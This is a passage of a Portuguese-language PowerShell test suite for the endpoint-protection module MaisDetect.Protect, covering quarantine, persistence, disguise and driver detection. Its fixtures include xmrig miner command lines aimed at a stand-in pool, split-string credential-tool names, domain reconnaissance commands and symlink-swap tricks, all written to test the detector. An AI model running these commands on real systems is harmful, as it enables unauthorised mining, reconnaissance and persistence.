        InModuleScope MaisDetect.Protect -Parameters @{ p = $pool; t = $t; mz = $mz } {
            $script:x = Join-Path $p 'wa2b4e.exe'; $x = $script:x
            [IO.File]::WriteAllText((Join-Path $t 'repoe.ps1'), "while (1) { Copy-Item C:\md\f.exe '$x'; Start-Sleep 7 }")
            [IO.File]::WriteAllText((Join-Path $t 'limpa.ps1'), "Remove-Item '$x'")
            [IO.File]::WriteAllText((Join-Path $t 'copia.ps1'), 'Copy-Item C:\dados\a.txt D:\b.txt')
            [IO.File]::WriteAllText((Join-Path $t 'sorteia.cmd'), "copy c:\md\f.exe $p\%random%.exe")
            Mock Get-MDLineScript { return , @([regex]::Matches($Linha, '\S+\.(ps1|cmd)') | ForEach-Object { $_.Value }) }
            Mock Test-MDOwnEngine { $false }; Mock Suspend-MDProcess { [pscustomobject]@{ Id = "s$ProcessId" } }; Mock Remove-MDPersistItem { @{ Tipo = $Item.Tipo; Nome = $Item.Nome } }
            $script:l = @(@(601, 'repoe.ps1', -1), @(602, 'limpa.ps1', -1), @(603, 'copia.ps1', -1), @(604, 'sorteia.cmd', -1), @(605, 'repoe.ps1', 1)); $script:dirT = $t
            Mock Get-CimInstance { foreach ($q in $script:l) { [pscustomobject]@{ ProcessId = $q[0]; ParentProcessId = 1; Name = 'powershell.exe'; ExecutablePath = 'C:\w\powershell.exe'; CommandLine = "powershell.exe -File $(Join-Path $script:dirT $q[1])"; CreationDate = (Get-Date).AddHours($q[2]) } } }
            Mock Get-MDPersistItem { foreach ($n in 'repoe.ps1', 'limpa.ps1') { [pscustomobject]@{ Tipo = 'Tarefa'; Nome = "T-$n"; Comando = "powershell.exe -File $(Join-Path $script:dirT $n)"; Local = '\'; Pid = 0; Exe = ''; Extra = ''; Desligado = $false } } }
            $script:dono = 'S-1-5-32-544'; Mock Get-MDFileOwnerSid { $script:dono }
            $pol = Import-MDPolicy; $est = New-MDRuleState
            [IO.File]::WriteAllBytes($x, $mz); [void](Move-MDToQuarantine -Caminho $x -Dias 0)
            [IO.File]::WriteAllBytes($x, $mz); [void](Move-MDToQuarantine -Caminho $x -Dias 0)   # a regra 72 tirou antes: só sobra a lista
            Invoke-MDReturnMinute -Policy $pol -Estado $est
            Should -Invoke Suspend-MDProcess -Times 2 -Exactly
            Should -Invoke Suspend-MDProcess -Times 1 -Exactly -ParameterFilter { $ProcessId -eq 601 }
            Should -Invoke Suspend-MDProcess -Times 1 -Exactly -ParameterFilter { $ProcessId -eq 604 }
            Should -Invoke Remove-MDPersistItem -Times 1 -Exactly -ParameterFilter { $Item.Nome -eq 'T-repoe.ps1' }
            $al = @(Get-MDProtectAlert | Where-Object { $_.Regra -eq 78 }); $al.Count | Should -Be 1
            $al[0].Mensagem | Should -Match 'powershell.exe \(601\)'; $al[0].Mensagem | Should -Match 'Gravado pela conta'; $al[0].Mensagem | Should -Not -Match 'pelo site do IIS'
            $script:dono = 'S-1-5-82-1-2'; $script:l = @(); Mock Get-MDPersistItem { }
            [IO.File]::WriteAllBytes($x, $mz); Invoke-MDReturnMinute -Policy $pol -Estado $est
            @(Get-MDProtectAlert | Where-Object { $_.Regra -eq 78 -and $_.Mensagem -match 'pelo site do IIS' }).Count | Should -Be 1
        }
    }
    It 'arquivo recriado que herdou o horário do antigo não esconde quem recria' {
        InModuleScope MaisDetect.Protect -Parameters @{ t = $t } {
            $c = Join-Path $t 'wa2b4e.exe'; $velho = (Get-Date).AddHours(-3)
            Add-MDRemovedItem -Caminho $c -Sha 'a' -Tamanho 100 -Criado $velho
            Add-MDRemovedItem -Caminho $c -Sha 'a' -Tamanho 100 -Criado $velho
            $i = @(Get-MDRemovedItem)[0]; $i.Pendente | Should -BeTrue
            ((Get-Date).ToUniversalTime().Ticks - [long]$i.Criado) | Should -BeLessThan 600000000
        }
    }
    It 'rastro: tira só o que tem prova, com cópia, e cita o resto' {
        $a = Join-Path $t 'wa2b4e.exe'; [IO.File]::WriteAllBytes($a, $mz)
        $o = Join-Path $t 'outra'; [void][IO.Directory]::CreateDirectory($o)
        [IO.File]::WriteAllBytes((Join-Path $o 'copia.exe'), $mz)
        [IO.File]::WriteAllText((Join-Path $o 'liga.cmd'), 'start wa2b4e.exe')
        [IO.File]::WriteAllText((Join-Path $o 'db2024.bat'), 'echo ok')
        [IO.File]::WriteAllBytes((Join-Path $o 'bkp2024.exe'), $mz + [byte[]]5)
        [IO.File]::WriteAllBytes((Join-Path $o 'assinado.exe'), $mz)
        InModuleScope MaisDetect.Protect -Parameters @{ a = $a; o = $o } {
            [void](Move-MDToQuarantine -Caminho $a -Dias 7)
            Mock Get-MDReleasedHash { }; $est = New-MDRuleState
            Invoke-MDTrailMinute -Policy (Import-MDPolicy) -Estado $est -Raiz ([pscustomobject]@{ Pasta = $o; Nivel = 1 })
            (@(Get-ChildItem $o | ForEach-Object Name | Sort-Object) -join ',') | Should -Be 'assinado.exe,bkp2024.exe,db2024.bat'
            $al = @(Get-MDProtectAlert | Where-Object { $_.Regra -eq 79 }); $al.Count | Should -Be 1; $al[0].Mensagem | Should -Match 'só para conferir: .*bkp2024.exe|só para conferir: .*db2024.bat'
            @(Get-MDAction | Where-Object { $_.Tipo -eq 'Quarentena' -and $_.Desfazer.Copia }).Count | Should -Be 2
        }
    }
    It 'módulo novo do IIS é avisado; os da primeira vez, não' {
        $c = Join-Path $t 'applicationHost.config'
        $m = '<configuration><system.webServer><globalModules><add name="A" image="C:\a.dll" />{0}</globalModules></system.webServer></configuration>'
        [IO.File]::WriteAllText($c, ($m -f ''))
        InModuleScope MaisDetect.Protect -Parameters @{ c = $c; m = $m; t = $t } {
            $pol = Import-MDPolicy; $est = New-MDRuleState
            Invoke-MDWebModuleCheck -Policy $pol -Estado $est -Config $c -Raiz $t
            [IO.File]::WriteAllText($c, ($m -f '<add name="B" image="C:\b.dll" />'))
            [IO.File]::WriteAllText((Join-Path $t 'web.config'), '<configuration><system.webServer><modules><add name="M" type="Ns.Mod, dll" /></modules></system.webServer></configuration>')
            Invoke-MDWebModuleCheck -Policy $pol -Estado $est -Config $c -Raiz $t; Invoke-MDWebModuleCheck -Policy $pol -Estado $est -Config $c -Raiz $t
            (@(Get-MDProtectAlert | Where-Object { $_.Regra -eq 75 } | ForEach-Object { ([regex]::Match($_.Mensagem, "'(\w)'")).Groups[1].Value } | Sort-Object) -join ',') | Should -Be 'B,M'
        }
    }
    It 'módulo sem assinatura dentro do inetsrv é apontado, e o do Windows pelo dono não é' {
        $d = Join-Path $t 'inetsrv'; [void][IO.Directory]::CreateDirectory($d); $f = Join-Path $d 'mau.dll'; [IO.File]::WriteAllBytes($f, $mz)
        $c = Join-Path $t 'a.config'; [IO.File]::WriteAllText($c, "<configuration><globalModules><add name='x' image='$f' /></globalModules></configuration>")
        InModuleScope MaisDetect.Protect -Parameters @{ c = $c; t = $t } { @(Get-MDWebWeakness -Config $c -Raiz $t | Where-Object { $_.Chave -like 'modulo|*' }).Count | Should -Be 1 }
    }
    It 'família: confirmada vai para a quarentena, dúvida só avisa, assinado fica' {
        foreach ($n in 'a.exe', 'b.exe', 'assinado.exe') { [IO.File]::WriteAllBytes((Join-Path $t $n), $mz) }
        InModuleScope MaisDetect.Protect -Parameters @{ t = $t } {
            Mock Get-MDFamilyRule { 80 }
            $s = "Windows_Cryptominer_Teste_00000000 $(Join-Path $t 'a.exe')`r`nWindows_Hacktool_Teste_00000000 $(Join-Path $t 'b.exe')`r`nWin32_Ransomware_LockBit $(Join-Path $t 'assinado.exe')"
            Invoke-MDFamilyResult -Saida $s -Policy (Import-MDPolicy) -Estado (New-MDRuleState)
            (@(Get-ChildItem $t | ForEach-Object Name | Sort-Object) -join ',') | Should -Be 'assinado.exe,b.exe'
            (@(Get-MDProtectAlert | Where-Object { $_.Regra -eq 80 } | ForEach-Object Acao | Sort-Object) -join ',') | Should -Be 'Avisou,Retirou'
        }
    }
    It 'família: ciclo inteiro com o YARA de verdade' -Skip:(-not (Test-Path '/usr/bin/yara')) {
        $l = Join-Path $t 'limpeza'; foreach ($d in 'bin', 'dados/yara') { [void][IO.Directory]::CreateDirectory((Join-Path $l $d)) }
        [IO.File]::WriteAllText((Join-Path $l 'bin/yarac64.exe'), "#!/bin/bash`nexec /usr/bin/yarac `"`$@`"`n")
        [IO.File]::WriteAllText((Join-Path $l 'bin/yara64.exe'), "#!/bin/bash`nl=`"`${@: -1}`"; iconv -f UTF-16LE -t UTF-8 `"`$l`" > `"`$l.u8`"; exec /usr/bin/yara `"`${@:1:`$#-1}`" `"`$l.u8`"`n")
        chmod +x (Join-Path $l 'bin/yarac64.exe') (Join-Path $l 'bin/yara64.exe')
        [IO.File]::WriteAllText((Join-Path $l 'dados/yara/arquivos.yar'), 'rule Windows_Cryptominer_Teste_00000000 { strings: $a = "MARCA-DE-TESTE" condition: $a }')
        $s = Join-Path $t 'site com espaço'; [void][IO.Directory]::CreateDirectory($s)
        [IO.File]::WriteAllBytes((Join-Path $s 'não.exe'), $mz + [Text.Encoding]::ASCII.GetBytes('MARCA-DE-TESTE')); [IO.File]::WriteAllBytes((Join-Path $s 'bom.exe'), $mz)
        InModuleScope MaisDetect.Protect -Parameters @{ l = $l; s = $s } {
            $pol = Import-MDPolicy; $est = New-MDRuleState
            foreach ($i in 1..3) { Invoke-MDFamilyMinute -Policy $pol -Estado $est -Raiz $s -Pasta $l; if ($est.Familias.Exec) { $est.Familias.Exec.P.WaitForExit(20000) | Should -BeTrue } }
            (@(Get-ChildItem $s | ForEach-Object Name) -join ',') | Should -Be 'bom.exe'
            $est.Familias.Falhas | Should -Be 0; (Read-MDBase 'familias').Count | Should -Be 2
        }
    }
}

Describe 'Endurecimento contra truques do invasor' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); [void][IO.Directory]::CreateDirectory($env:MAISDETECT_HOME)
        $script:t = Join-Path $TestDrive ('d' + [guid]::NewGuid().ToString('N')); [void][IO.Directory]::CreateDirectory($script:t)
        $script:mz = [byte[]](77, 90) + (New-Object byte[] 3000)
    }
    It 'nome solto na linha de comando não passa por Mais Detect' {
        InModuleScope MaisDetect.Protect {
            $antes = $env:ProgramFiles; $env:ProgramFiles = 'C:\Program Files'
            try {
                $ps = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
                Test-MDOwnCommand $ps 'powershell.exe -c "x" # MaisDetect.ps1' | Should -BeFalse
                Test-MDOwnCommand 'C:\x\mau.exe' 'mau.exe -File "C:\Program Files\MaisDetect\MaisDetect.ps1"' | Should -BeFalse
                Test-MDOwnCommand $ps 'powershell.exe -File "C:\Program Files\MaisDetect\MaisDetect.ps1.mau.ps1"' | Should -BeFalse
                Test-MDOwnCommand $ps '"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -NoProfile -NonInteractive -ExecutionPolicy Bypass -File "C:\Program Files\MaisDetect\limpeza\LimpaMaquina.ps1" -Limpar' | Should -BeTrue
            } finally { $env:ProgramFiles = $antes }
        }
    }
    It 'pasta temporária do site trocada por atalho: não apaga nem muda permissão no destino' {
        $alvo = Join-Path $t 'Winthor'; [void][IO.Directory]::CreateDirectory($alvo); [IO.File]::WriteAllBytes((Join-Path $alvo 'wa2b4e.exe'), $mz)
        $l = Join-Path $t 'Users/DefaultAppPool/AppData/Local'; [void][IO.Directory]::CreateDirectory($l)
        New-Item -ItemType SymbolicLink -Path (Join-Path $l 'Temp') -Target $alvo | Out-Null
        InModuleScope MaisDetect.Protect -Parameters @{ p = (Join-Path $l 'Temp'); alvo = $alvo } {
            Test-MDSwappedPath $p | Should -BeTrue; Test-MDSwappedPath $alvo | Should -BeFalse
            (Move-MDToQuarantine -Caminho (Join-Path $p 'wa2b4e.exe') -Dias 0).Removido | Should -BeFalse
            { Set-MDDenyExecute -Pasta $p -Sid 'S-1-1-0' } | Should -Throw '*atalho*'
            (@(Get-ChildItem $alvo | ForEach-Object Name) -join ',') | Should -Be 'wa2b4e.exe'
        }
    }
    It 'aponta conta comum com acesso, e retira o arquivo mesmo sem conseguir segurar a pasta' {
        $p = Join-Path $t 'Users/DefaultAppPool/AppData/Local/Temp'; [void][IO.Directory]::CreateDirectory($p); $f = Join-Path $p 'wa2b4e.exe'; [IO.File]::WriteAllBytes($f, $mz)
        InModuleScope MaisDetect.Protect -Parameters @{ f = $f } {
            $r = { param($s, $k) [pscustomobject]@{ AccessControlType = $k; IdentityReference = [pscustomobject]@{ Value = $s } } }
            (Get-MDStrangeAccess @((& $r 'S-1-5-18' 'Allow'), (& $r 'S-1-5-32-544' 'Allow'), (& $r 'S-1-5-32-545' 'Allow'), (& $r 'S-1-1-0' 'Deny'))) -join ',' | Should -Be 'S-1-5-32-545'
            Mock Lock-MDFolder { }
            (Move-MDToQuarantine -Caminho $f -Dias 0).Removido | Should -BeTrue
        }
    }
    It 'limpa atalho plantado na pasta de dados sem tocar no destino' {
        $fora = Join-Path $t 'fora'; $dados = Join-Path $t 'dados'; foreach ($d in $fora, $dados) { [void][IO.Directory]::CreateDirectory($d) }
        [IO.File]::WriteAllText((Join-Path $fora 'a.txt'), 'x'); [IO.File]::WriteAllText((Join-Path $dados 'policy.json'), 'x')
        New-Item -ItemType SymbolicLink -Path (Join-Path $dados 'link') -Target $fora | Out-Null
        InModuleScope MaisDetect.Protect -Parameters @{ d = $dados } { Clear-MDPlantedItem $d | Should -Be 1 }
        [IO.File]::Exists((Join-Path $fora 'a.txt')) | Should -BeTrue; (@(Get-ChildItem $dados | ForEach-Object Name) -join ',') | Should -Be 'policy.json'
    }
    It 'assinatura feita em casa não vale na pasta do site, e data forjada não engana' {
        $p = Join-Path $t 'Users/DefaultAppPool/AppData/Local/Temp'; [void][IO.Directory]::CreateDirectory($p); $f = Join-Path $p 'a.exe'; $o = Join-Path $t 'a.exe'
        foreach ($x in $f, $o) { [IO.File]::WriteAllBytes($x, $mz) }
        InModuleScope MaisDetect.Protect -Parameters @{ f = $f; o = $o } {
            $script:ass = 'Valida'; Mock Get-MDFileSignature { $script:ass }
            Get-MDQuickSignature $f | Should -Be 'Valida'; $script:ass = 'Duvidosa'; Get-MDQuickSignature $f | Should -Be 'Invalida'
            Get-MDQuickSignature $o | Should -Be 'Duvidosa'
        }
    }
    It 'vê script inchado e .hta com cara de nota de resgate' {
        [IO.File]::WriteAllText((Join-Path $t 'grande.cmd'), (('rem ' + ('x' * 96) + "`r`n") * 9000) + 'xmrig.exe -o stratum+tcp://pool.exemplo.com:3333 -u carteira --donate-level 1')
        [IO.File]::WriteAllText((Join-Path $t 'readme.hta'), '<script>run("xmrig.exe -o stratum+tcp://pool.exemplo.com:3333 -u carteira --donate-level 1")</script>')
        [IO.File]::WriteAllText((Join-Path $t 'readme.txt'), 'seus arquivos')
        InModuleScope MaisDetect.Protect -Parameters @{ t = $t } { (@(Get-MDWebInfection -Pasta $t | ForEach-Object { $_.Arquivo.Name } | Sort-Object) -join ',') | Should -Be 'grande.cmd,readme.hta' }
    }
    It 'não corta o endereço do SOC, e o bloqueio tem prazo' {
        InModuleScope MaisDetect.Protect {
            [IO.File]::WriteAllText((Join-Path (Get-MDDataPath) 'soc-envio.json'), '{"Url":"https://8.8.4.4:9443/"}')
            Mock New-NetFirewallRule { }; Mock Get-NetTCPConnection { }
            Block-MDAttackerAddress -Destino 'http://8.8.4.4/x', 'http://9.9.9.10/y' -Policy (Import-MDPolicy)
            Should -Invoke New-NetFirewallRule -Times 1 -Exactly -ParameterFilter { ($RemoteAddress -join ',') -eq '9.9.9.10' }
            $a = @(Get-MDAction | Where-Object { $_.Tipo -eq 'BloqueioMineracao' })[0]; ([datetime]$a.ExpiraEm) | Should -BeGreaterThan (Get-Date).AddDays(29)
        }
    }
}

Describe 'Disfarces e reconhecimento (82, 95, 96, 97 e 100)' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); [void][IO.Directory]::CreateDirectory($env:MAISDETECT_HOME); Push-Location -LiteralPath $TestDrive
    }
    AfterEach { Pop-Location }
    It 'reconhece <c> (original "<o>") como <r>, pausar <p>' -ForEach @(
        @{ c = 'C:\Users\a\Downloads\gmer.exe'; o = ''; r = 82; p = $true; s = 'Invalida'; l = '' }
        @{ c = 'C:\Temp\x7k.exe'; o = 'pchunter64'; r = 82; p = $true; s = 'Valida'; l = '' }
        @{ c = 'C:\Temp\tdsskiller.exe'; o = 'tdsskiller'; r = 82; p = $true; s = 'Valida'; l = 'tdsskiller.exe -dcsvc MBAMService' }
        @{ c = 'C:\Temp\tdsskiller.exe'; o = 'tdsskiller'; r = 0; p = $false; s = 'Valida'; l = 'tdsskiller.exe' }
        @{ c = 'C:\Tools\ProcessHacker.exe'; o = 'processhacker'; r = 82; p = $false; s = 'Valida'; l = '' }
        @{ c = 'C:\Temp\wf77.exe'; o = 'powershell'; r = 95; p = $true; s = 'Valida'; l = '' }
        @{ c = 'C:\Windows\System32\cmd.exe'; o = 'cmd'; r = 0; p = $false; s = 'Valida'; l = '' }
        @{ c = 'C:\Tools\PsExec64.exe'; o = 'psexec'; r = 0; p = $false; s = 'Valida'; l = '' }
        @{ c = 'C:\Windows\System32\sethc.exe'; o = 'cmd'; r = 0; p = $false; s = 'Valida'; l = '' }
        @{ c = 'C:\ProgramData\svchost.exe'; o = ''; r = 96; p = $true; s = 'Invalida'; l = '' }
        @{ c = 'C:\ProgramData\svchost.exe'; o = 'powershell'; r = 96; p = $true; s = 'Valida'; l = '' }
        @{ c = 'C:\Backup\explorer.exe'; o = 'explorer'; r = 96; p = $false; s = 'Valida'; l = '' }
        @{ c = 'C:\Windows\System32\svch0st.exe'; o = ''; r = 96; p = $true; s = 'Invalida'; l = '' }
        @{ c = 'C:\Users\a\boleto.pdf.exe'; o = ''; r = 97; p = $true; s = 'Invalida'; l = '' }
        @{ c = 'C:\Users\a\nota.xml   .exe'; o = ''; r = 97; p = $true; s = 'Invalida'; l = '' }
        @{ c = 'C:\inetpub\wwwroot\up\foto.jpg'; o = ''; r = 97; p = $true; s = 'Invalida'; l = '' }
        @{ c = 'C:\Program Files\App\motor.dat'; o = ''; r = 97; p = $false; s = 'Invalida'; l = '' }
        @{ c = 'C:\Program Files\App\motor.dat'; o = ''; r = 0; p = $false; s = 'Valida'; l = '' }
        @{ c = 'C:\Winthor\PROD\MOD-032\PCSIS3301.exe'; o = 'pcsis3301'; r = 0; p = $false; s = 'Invalida'; l = '' }
        @{ c = 'C:\Temp\af.exe'; o = 'adfind'; r = 100; p = $true; s = 'Invalida'; l = '' }
        @{ c = 'C:\Temp\q.exe'; o = ''; r = 100; p = $true; s = 'Invalida'; l = 'q.exe -f (objectcategory=computer)' }
        @{ c = 'C:\Tools\Advanced_IP_Scanner.exe'; o = 'advanced_ip_scanner'; r = 100; p = $false; s = 'Valida'; l = '' }
    ) {
        $x = $_
        InModuleScope MaisDetect.Protect -Parameters @{ x = $x } {
            $script:x = $x; Mock Get-MDQuickSignature { $script:x.s }; Mock Get-MDExeInfoVista { @{ Original = $script:x.o; Empresa = 'Microsoft Corporation' } }
            # No Linux o arquivo não existe com caminho do Windows: cria um com o mesmo nome.
            $cam = $x.c; [IO.File]::WriteAllText($cam, 'x')
            try { $h = Test-MDDisguise -Original $x.o -Processo ([pscustomobject]@{ Nome = ($cam -split '\\')[-1]; Caminho = $cam; Linha = $x.l; Pai = ''; PaiPid = 0; Pid = 50; Usuario = 'EMP\a' }) }
            finally { [IO.File]::Delete($cam) }
            if ($x.r -eq 0) { $h | Should -BeNullOrEmpty } else { $h.Regra | Should -Be $x.r; [bool]$h.Pausar | Should -Be $x.p }
        }
    }
    It '16: pega a ferramenta de senha só pelo nome do arquivo' {
        InModuleScope MaisDetect.Protect {
            foreach ($n in (('mimi' + 'katz') + '64.exe'), (('ru' + 'beus') + '.exe'), (('nano' + 'dump') + '.x64.exe')) { (Test-MDProcessRule -Processo ([pscustomobject]@{ Nome = $n; Caminho = "C:\T\$n"; Linha = ''; Pai = ''; Usuario = '' })).Regra | Should -Be 16 }
        }
    }
    It '96: svchost aberto pelo programa errado culpa quem abriu; o Windows e o antivírus passam' {
        InModuleScope MaisDetect.Protect {
            Mock Get-MDQuickSignature { 'Valida' }
            $p = { param($pai) [pscustomobject]@{ Nome = 'svchost.exe'; Caminho = 'C:\Windows\System32\svchost.exe'; Linha = 'svchost.exe -k netsvcs'; Pai = $pai; PaiPid = 9; Pid = 50; Usuario = '' } }
            Test-MDDisguise -Processo (& $p 'C:\Windows\System32\services.exe') -Original 'svchost' | Should -BeNullOrEmpty
            Test-MDDisguise -Processo (& $p 'C:\ProgramData\Microsoft\Windows Defender\Platform\4\MsMpEng.exe') -Original 'svchost' | Should -BeNullOrEmpty
            Test-MDDisguise -Processo (& $p '') -Original 'svchost' | Should -BeNullOrEmpty
            $h = Test-MDDisguise -Processo (& $p 'C:\Windows\System32\cmd.exe') -Original 'svchost'
            $h.Regra | Should -Be 96; $h.Pausar | Should -BeTrue; $h['PausarPai'] | Should -BeTrue
            (Test-MDDisguise -Processo (& $p 'C:\App\bom.exe') -Original 'svchost').Pausar | Should -BeFalse
        }
    }
    It '97: instalador só fica no registro' {
        InModuleScope MaisDetect.Protect {
            Mock Get-MDQuickSignature { 'Invalida' }
            $c = 'C:\Users\a\AppData\Local\Temp\is-AB12C.tmp\setup.tmp'; [IO.File]::WriteAllText($c, 'x')
            try { $h = Test-MDDisguise -Processo ([pscustomobject]@{ Nome = 'setup.tmp'; Caminho = $c; Linha = ''; Pai = '' }) } finally { [IO.File]::Delete($c) }
            $h.Regra | Should -Be 97; $h.SoRegistro | Should -BeTrue; $h.Pausar | Should -BeFalse
        }
    }
    It '100: cinco comandos diferentes em 10 minutos avisam uma vez; repetidos, antigos e do próprio Mais Detect não' {
        InModuleScope MaisDetect.Protect {
            $script:nosso = $false; Mock Test-MDOwnEngine { $script:nosso }
            $e = @{}; $r = { param($n, $l, $q, $u = 'EMP\ana') Add-MDReconCommand -Estado $e -Agora $q -Processo ([pscustomobject]@{ Nome = "$n.exe"; Linha = $l; PaiPid = 99; Usuario = $u }) }
            $t = Get-Date
            foreach ($i in 1..6) { & $r 'whoami' 'whoami /all' $t | Should -BeNullOrEmpty }
            & $r 'net' 'net user' $t | Should -BeNullOrEmpty; & $r 'net1' 'C:\Windows\system32\net1 user' $t | Should -BeNullOrEmpty
            & $r 'net' 'net user joao /add' $t | Should -BeNullOrEmpty
            & $r 'nltest' 'nltest /dclist:' $t | Should -BeNullOrEmpty; & $r 'net' 'net group "domain admins" /domain' $t | Should -BeNullOrEmpty
            $script:nosso = $true; & $r 'systeminfo' 'systeminfo' $t | Should -BeNullOrEmpty; $script:nosso = $false
            & $r 'ipconfig' 'ipconfig' $t | Should -BeNullOrEmpty
            & $r 'systeminfo' 'systeminfo' $t.AddMinutes(20) | Should -BeNullOrEmpty
            foreach ($c in 'whoami', 'nltest', 'quser') { & $r $c $c $t.AddMinutes(21) | Should -BeNullOrEmpty }
            (& $r 'net' 'net view' $t.AddMinutes(22)).Tipos.Count | Should -Be 5
            & $r 'net' 'net view' $t.AddMinutes(22) | Should -BeNullOrEmpty
        }
    }
    It 'pausa o programa do 4688 e respeita Observar' {
        InModuleScope MaisDetect.Protect {
            Mock Suspend-MDProcess { [pscustomobject]@{ Id = 'a1' } }; Mock Write-MDAlert { }; Mock Find-MDLogonOrigin { '' }; Mock Get-MDExeInfoVista { @{ Original = 'powershell'; Empresa = 'Microsoft' } }; Mock Get-MDHitTarget { '' }
            $pol = Import-MDPolicy; $e = New-MDRuleState
            $p = [pscustomobject]@{ Nome = 'wf77.exe'; Caminho = 'C:\Temp\wf77.exe'; Linha = 'wf77.exe -nop'; Pai = ''; PaiPid = 0; Pid = 777; Usuario = 'EMP\a'; UsuarioAlvo = ''; LogonId = '' }
            Invoke-MDProcessRule -Processo $p -Policy $pol -Estado $e | Should -Be 'Pausou o programa'
            Should -Invoke Suspend-MDProcess -Times 1 -Exactly -ParameterFilter { $ProcessId -eq 777 }
            Mock Get-MDRuleStage { if ($Id -eq 95) { 'Observar' } else { 'Ativado' } }
            Invoke-MDProcessRule -Processo $p -Policy $pol -Estado (New-MDRuleState) | Should -Be 'Só observou'
            Should -Invoke Suspend-MDProcess -Times 1 -Exactly
        }
    }
}

Describe 'Drivers, tarefa invisível e esconderijos (81, 98 e 99)' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); [void][IO.Directory]::CreateDirectory($env:MAISDETECT_HOME)
        $script:t = Join-Path $TestDrive ('d' + [guid]::NewGuid().ToString('N')); [void][IO.Directory]::CreateDirectory("$($script:t)/dados")
        InModuleScope MaisDetect.Protect -Parameters @{ t = $script:t } {
            $script:t = $t; Mock Write-MDAlert { }
            [IO.File]::WriteAllText("$t/mau.sys", 'mau'); [IO.File]::WriteAllText("$t/fraco.sys", 'fraco'); [IO.File]::WriteAllText("$t/bom.sys", 'bom')
            [IO.File]::WriteAllText("$t/dados/drivers-maliciosos.txt", (Get-MDSha256 "$t/mau.sys")); [IO.File]::WriteAllText("$t/dados/drivers-vulneraveis.txt", (Get-MDSha256 "$t/fraco.sys").ToLower() + "`r`n")
            Mock Get-MDFamilyFolder { $script:t }
        }
    }
    It '81: resolve o caminho do driver' {
        InModuleScope MaisDetect.Protect {
            $a = $env:windir; $env:windir = 'C:\Windows'
            try {
                Resolve-MDDriverPath '\??\C:\x\y.sys' | Should -Be 'C:\x\y.sys'; Resolve-MDDriverPath '\SystemRoot\System32\drivers\a.sys' | Should -Be 'C:\Windows\System32\drivers\a.sys'
                Resolve-MDDriverPath 'system32\DRIVERS\a.sys' | Should -Be 'C:\Windows\system32\DRIVERS\a.sys'; Resolve-MDDriverPath '"C:\p q\a.sys"' | Should -Be 'C:\p q\a.sys'
            } finally { $env:windir = $a }
        }
    }
    It '81: desliga o malicioso, só avisa do vulnerável, ignora o resto, e respeita o Desfazer' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState
            Mock Get-MDDriver { foreach ($n in 'mau', 'fraco', 'bom') { [pscustomobject]@{ Nome = $n; Caminho = "$($script:t)/$n.sys"; Rodando = $true; Inicio = 'Manual' } }; [pscustomobject]@{ Nome = 'parado'; Caminho = "$($script:t)/mau.sys"; Rodando = $false; Inicio = 'Disabled' } }
            Mock Get-MDRegistryValue { [pscustomobject]@{ Existe = $true; Valor = 1 } } -ParameterFilter { $Name -eq 'Start' }; Mock Set-MDRegistryValue { }; Mock Get-MDQuickSignature { 'Valida' }
            function sc.exe { $global:LASTEXITCODE = 0 }
            Invoke-MDDriverMinute -Policy $pol -Estado $e
            Should -Invoke Set-MDRegistryValue -Times 1 -Exactly -ParameterFilter { $Path -like '*\Services\mau' -and $Value -eq 4 }
            Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Regra -eq 81 -and $Acao -eq 'Desligou' }
            Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Regra -eq 81 -and $Acao -eq 'Avisou' -and $Mensagem -match 'fraco' }
            $a = @(Get-MDAction | Where-Object { $_.Tipo -eq 'ItemInicializacao' })[0]; $a.Desfazer.Inicio | Should -Be 'system'
            Restore-MDStartItem $a.Desfazer
            $e.Drivers.Prox = [datetime]::MinValue; $e.Avisos = @{}
            Invoke-MDDriverMinute -Policy $pol -Estado $e
            Should -Invoke Set-MDRegistryValue -Times 1 -Exactly
        }
    }
    It '81: confere na hora o driver instalado (evento 7045)' {
        InModuleScope MaisDetect.Protect {
            Mock Invoke-MDDriverFinding { "$Tipo $Agora" }; $pol = Import-MDPolicy
            Invoke-MDDriverEvent -Nome 'x' -Caminho "$($script:t)/mau.sys" -Policy $pol -Estado @{} | Should -Be 'Mau True'
            Invoke-MDDriverEvent -Nome 'x' -Caminho "$($script:t)/bom.sys" -Policy $pol -Estado @{} | Should -Be ''
            Invoke-MDDriverEvent -Nome 'x' -Caminho 'C:\Windows\svc.exe' -Policy $pol -Estado @{} | Should -Be ''
        }
    }
    It '98: só a tarefa sem permissão, conferida duas vezes' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState
            Mock Start-Sleep { }; Mock Get-MDTaskTree { foreach ($n in 'Boa', 'Ruim', 'Nova') { [pscustomobject]@{ Nome = "\$n"; Chave = "HKLM:\x\$n"; Id = 'i'; TemPermissao = ($n -eq 'Boa') } } }
            Mock Get-MDRegValue { if ($Chave -like '*Nova') { @{ Id = 'i'; SD = [byte[]](1..40) } } else { @{ Id = 'i' } } }
            Mock Get-MDTaskFileCommand { 'C:\x\a.exe' }; Mock Show-MDHiddenTask { [pscustomobject]@{ Id = 'z' } }
            Invoke-MDHiddenTaskMinute -Policy $pol -Estado $e
            Should -Invoke Show-MDHiddenTask -Times 1 -Exactly -ParameterFilter { $Tarefa.Nome -eq '\Ruim' }
            Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Regra -eq 98 -and $Acao -eq 'Mostrou e desligou' }
        }
    }
    It '99: julga o item pelo arquivo e pelo alvo' {
        InModuleScope MaisDetect.Protect {
            [IO.File]::WriteAllText("$($script:t)/x.dll", 'x'); $script:as = 'Invalida'; Mock Get-MDQuickSignature { $script:as }
            $i = { param($t, $a, $q = 'app.exe') [pscustomobject]@{ Tipo = $t; Local = 'k'; Nome = 'n'; Valor = 'v'; Arquivos = @($a); Quem = $q } }
            Test-MDHideoutItem (& $i 'Pacote de senha' "$($script:t)/x.dll") | Should -Match 'sem assinatura'
            Test-MDHideoutItem (& $i 'Pacote de senha' "$($script:t)/x.dll") -JaExistia | Should -Be ''
            Test-MDHideoutItem (& $i 'Pacote de senha' 'C:\nao\existe.dll') | Should -Be ''
